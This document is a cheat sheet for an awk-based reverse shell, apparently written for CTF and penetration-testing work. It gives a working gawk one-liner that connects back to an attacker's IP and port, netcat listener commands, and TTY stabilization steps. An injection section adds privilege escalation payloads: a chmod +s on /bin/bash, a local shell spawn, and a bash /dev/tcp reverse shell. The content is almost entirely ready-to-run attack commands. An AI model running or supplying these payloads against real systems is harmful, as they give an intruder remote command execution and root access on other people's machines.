# awk Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

This is the last-resort shell for a stripped box that has gawk but no Python, Perl, or usable netcat. It needs gawk, not mawk, for the `/inet/tcp/` support.

## Usage
Fill in your local IP (tun0 on HTB/THM) and port, then run the one-liner on the target.

```bash
awk 'BEGIN{s="/inet/tcp/0/IP/PORT";while(42){do{printf "shell>" |& s;s |& getline c;if(c){while((c |& getline) > 0) print $0 |& s;close(c);}}while(c!="exit")close(s);}}' /dev/null
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

## Stabilization
This loop is non-interactive and cannot be upgraded in place. Use it to fire a cleaner shell at a second listener, then stabilize that one.

1. Start a second listener locally on another port.

```bash
nc -lvnp PORT2
```

2. Through the awk shell, run a proper payload, for example the Bash or Python one-liner, pointed at `PORT2`.

3. On the new session, spawn a pty on the target.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

4. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

5. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.

## Injection variant (privilege escalation)

When a root script builds an awk program from your input, or you can edit an `awk -f` script, inject one of these.

Into the awk program run as root:

```awk
BEGIN{system("chmod +s /bin/bash")}
```

Local shell as a standalone line:

```bash
awk 'BEGIN{system("/bin/bash")}'
```

Reverse shell, the inner quotes escaped for the awk string:

```awk
BEGIN{system("bash -c \"bash -i >& /dev/tcp/IP/PORT 0>&1\"")}
```
